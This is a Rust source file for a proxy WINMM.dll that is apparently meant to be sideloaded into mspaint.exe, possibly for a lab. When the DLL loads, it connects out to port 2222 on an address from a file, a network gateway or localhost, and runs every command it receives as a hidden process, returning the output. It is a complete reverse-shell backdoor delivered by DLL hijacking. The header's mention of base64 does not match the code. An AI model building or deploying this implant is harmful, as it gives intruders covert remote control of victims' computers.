// WINMM.dll payload for ocbridge: connects to the phone, receives base64
// commands, executes them via cmd.exe, returns base64-encoded output.

#![allow(non_snake_case)]
#![cfg(windows)]
use shlex;
use std::ffi::c_void;
use std::io::ErrorKind::WouldBlock;
use std::io::{Read, Write};
use std::net::TcpStream;
use std::net::{Ipv4Addr, Ipv6Addr};
use std::os::windows::process::CommandExt;
use std::process::Command;
use std::sync::{Arc, Mutex};
use std::time::Duration;
use std::{fs, thread};

use windows_sys::Win32::{
    Foundation::{HINSTANCE, NO_ERROR},
    NetworkManagement::IpHelper::{FreeMibTable, GetIpForwardTable2, MIB_IPFORWARD_ROW2},
    Networking::WinSock::{AF_INET, AF_INET6, AF_UNSPEC},
    System::{
        LibraryLoader::DisableThreadLibraryCalls, SystemServices::DLL_PROCESS_ATTACH,
        Threading::CREATE_NO_WINDOW,
    },
};

const MARK: &str = "CAND:mspaint_winmm:";

// --- Helpers ---

fn send_all(stream: &mut TcpStream, data: &[u8]) -> bool {
    //win_msgbox::information::<win_msgbox::Okay>(unsafe { str::from_utf8_unchecked(data) }).show();
    let mut sent = 0;
    while sent < data.len() {
        match stream.write(&data[sent..]) {
            Ok(n) if n > 0 => sent += n,
            _ => return false,
        }
    }
    true
}

fn read_file(path: &str) -> Option<String> {
    fs::read_to_string(path).ok()
}

fn get_gateways() -> Vec<String> {
    let mut table = std::ptr::null_mut();
    let rc = unsafe { GetIpForwardTable2(AF_UNSPEC, &mut table) };
    if rc != NO_ERROR {
        return vec![];
    }
    let rows: &[MIB_IPFORWARD_ROW2] = unsafe {
        let data = std::ptr::addr_of!((*table).Table).cast::<MIB_IPFORWARD_ROW2>();
        let len = (*table).NumEntries as usize;
        std::slice::from_raw_parts(data, len)
    };

    // https://github.com/ProtonVPN/protun/blob/1829b00a27071ae3a3ad3f6c791add88c5c6eaec/src/connection/windows/helpers/routing_table.rs#L288
    let mapped: Vec<String> = rows
        .iter()
        .filter_map(|r| unsafe {
            let ip = r.NextHop;

            if ip.si_family == AF_INET {
                let octets: [u8; 4] = ip.Ipv4.sin_addr.S_un.S_addr.to_ne_bytes();
                let ipv4: Ipv4Addr = Ipv4Addr::from_octets(octets);
                return Some(ipv4.to_string());
            }

            if ip.si_family == AF_INET6 {
                let words: [u16; 8] = ip.Ipv6.sin6_addr.u.Word;
                let ipv6: Ipv6Addr = Ipv6Addr::from_segments(words);
                return Some(ipv6.to_string());
            }
            None
        })
        .collect();
    unsafe {
        FreeMibTable(table.cast());
    }
    mapped
}

fn run_and_reply_command(cmd: String) -> Vec<u8> {
    let tmp_dir = ".\\tmp";
    let _ = fs::create_dir_all(tmp_dir);

    let Some(lex) = shlex::split(&cmd) else {
        return format!("{}ERROR: {}", MARK, "invalid command").into();
    };

    let Some((bin, args)) = lex.split_first() else {
        return format!("{}ERROR: {}", MARK, "invalid command").into();
    };

    let output = Command::new(bin)
        .args(args)
        .creation_flags(CREATE_NO_WINDOW)
        .output();

    let reply = match output {
        Ok(o) => {
            let mut result: Vec<u8> = MARK.into();
            result.extend(o.stdout);
            result.extend(b"\n--stderr--\n");
            result.extend(o.stderr);
            result
        }
        Err(e) => format!("{}ERROR: {}", MARK, e).into(),
    };

    reply
}

fn bridge_session() {
    // Read destination
    let destination_addrs = {
        let mut results = Vec::<String>::new();
        if let Some(contents) = read_file("dest.txt") {
            results.push(contents.trim().to_string());
        }
        results.extend(get_gateways());
        results.push("127.0.0.1".to_string());
        results.dedup();
        results
    };

    let stream: Option<TcpStream> = destination_addrs
        .iter()
        .filter_map(|dest: &String| {
            println!("CONNECTING TO ADDRESS: {}", dest);
            let socket_addr = format!("{}:2222", dest).parse().ok()?;
            let t = Duration::from_millis(500);
            let stream: TcpStream = TcpStream::connect_timeout(&socket_addr, t).ok()?;
            Some(stream)
        })
        .next();

    let Some(mut stream) = stream else {
        return;
    };

    // Configure stream parameters
    let _ = stream.set_read_timeout(Some(Duration::from_millis(500)));
    let _ = stream.set_nonblocking(true);

    // Greet
    if !send_all(&mut stream, b"ocbridge-lab-2026\n") {
        return;
    }

    let reply_result = Arc::new(Mutex::default());

    thread::scope(|s| {
        // Serve commands
        let mut cmd_buf = vec![0u8; 0x1000000];
        loop {
            // stream.read blocks until a new request is ready.
            let size = match stream.read(&mut cmd_buf) {
                Err(e) if e.kind() == WouldBlock => 0,
                Err(e) => {
                    eprintln!("{}", e);
                    return;
                }
                Ok(0) => return, // EOF, connection closed
                Ok(n) => n,
            };

            if size > 0 {
                let cmd_str: String = {
                    let lossy = String::from_utf8_lossy(&cmd_buf[..size]).into_owned();
                    lossy.trim_end_matches(['\r', '\n']).to_string()
                };
                s.spawn(|| {
                    let reply: Vec<u8> = run_and_reply_command(cmd_str);
                    *reply_result.lock().unwrap() = Some(reply);
                });
            }

            thread::sleep(Duration::from_millis(10));
            if let Ok(mut lock) = reply_result.try_lock()
                && let Some(reply) = lock.as_ref()
            {
                send_all(&mut stream, &reply);
                *lock = None;
            }
        }
    });
}

#[unsafe(no_mangle)]
pub extern "system" fn DllMain(inst: HINSTANCE, reason: u32, _reserved: *mut c_void) -> i32 {
    if reason != DLL_PROCESS_ATTACH {
        return 1;
    };
    unsafe {
        DisableThreadLibraryCalls(inst);
    };
    thread::spawn(|| {
        loop {
            bridge_session();
            thread::spawn(|| {
                win_msgbox::information::<win_msgbox::Okay>("I will reconnect!").show()
            });
        }
    });
    return 1;
}

// `mspaint.exe` will crash unless this shim method is attached with the DLL.
#[unsafe(no_mangle)]
pub extern "system" fn timeGetTime() {}
